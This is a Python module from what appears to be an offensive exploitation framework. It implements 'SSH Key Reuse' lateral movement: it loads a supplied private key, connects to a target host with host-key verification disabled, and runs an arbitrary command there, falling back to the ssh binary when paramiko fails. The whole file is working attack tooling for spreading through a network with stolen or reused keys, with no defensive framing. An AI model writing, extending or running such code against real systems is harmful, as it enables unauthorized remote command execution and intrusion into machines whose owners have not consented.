import subprocess
import os
import paramiko
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class SSHKeyReuse:
    def __init__(self, logger=None):
        self.name = "SSH Key Reuse"
        self.description = "Real SSH key-based lateral movement"
        self.target_os = "Linux/Unix"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def exploit(self, target: str, username: str, key_path: str, command: str, port: int = 22) -> Dict[str, Any]:
        results = {
            "target": target,
            "exploit": self.name,
            "status": "pending",
            "details": {},
            "command": command,
            "output": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"SSH Key Reuse lateral movement to {target}:{port}", LogLevel.WARNING, indent=1)
                self.logger.log(f"User: {username}, Key: {key_path}", LogLevel.INFO, indent=2)
            
            if not os.path.exists(key_path):
                results["status"] = "failed"
                results["details"]["reason"] = f"Key file not found: {key_path}"
                if self.logger:
                    self.logger.log(f"Key file not found: {key_path}", LogLevel.ERROR, indent=2)
                return results
            
            ssh_result = self._execute_ssh_real(target, port, username, key_path, command)
            
            if ssh_result and ssh_result.get("success"):
                results["status"] = "successful"
                results["details"]["command_executed"] = command
                results["details"]["lateral_movement"] = True
                results["details"]["output"] = ssh_result.get("output", "")
                results["details"]["session_id"] = ssh_result.get("session_id")
                results["output"] = ssh_result.get("output")
                
                if self.logger:
                    self.logger.log(f"Command executed successfully on {target}", LogLevel.SUCCESS, indent=2)
                    if ssh_result.get("output"):
                        self.logger.log(f"Output: {ssh_result['output'][:100]}", LogLevel.INFO, indent=3)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = ssh_result.get("error", "SSH execution failed") if ssh_result else "SSH execution failed"
                if self.logger:
                    self.logger.log(f"Lateral movement failed: {results['details']['reason']}", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _execute_ssh_real(self, target: str, port: int, username: str, key_path: str, command: str) -> Optional[Dict[str, Any]]:
        try:
            pkey = paramiko.RSAKey.from_private_key_file(key_path)
            
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(target, port=port, username=username, pkey=pkey, timeout=10)
            
            stdin, stdout, stderr = ssh.exec_command(command, timeout=10)
            output = stdout.read().decode('utf-8', errors='ignore')
            error = stderr.read().decode('utf-8', errors='ignore')
            
            ssh.close()
            
            return {
                "success": True,
                "output": output if output else error,
                "session_id": f"ssh_key_{target}_{username}"
            }
        except paramiko.ssh_exception.AuthenticationException:
            return {
                "success": False,
                "error": "Authentication failed with provided key"
            }
        except Exception as e:
            try:
                return self._execute_ssh_fallback(target, port, username, key_path, command)
            except:
                return {
                    "success": False,
                    "error": str(e)
                }
    
    def _execute_ssh_fallback(self, target: str, port: int, username: str, key_path: str, command: str) -> Dict[str, Any]:
        try:
            ssh_cmd = [
                "ssh",
                "-i", key_path,
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-p", str(port),
                f"{username}@{target}",
                command
            ]
            
            result = subprocess.run(
                ssh_cmd,
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                return {
                    "success": True,
                    "output": result.stdout.decode('utf-8', errors='ignore'),
                    "session_id": f"ssh_key_{target}_{username}"
                }
            else:
                return {
                    "success": False,
                    "error": result.stderr.decode('utf-8', errors='ignore') if result.stderr else "Command failed"
                }
        except Exception as e:
            return {
                "success": False,
                "error": str(e)
            }

lateral_module = SSHKeyReuse()
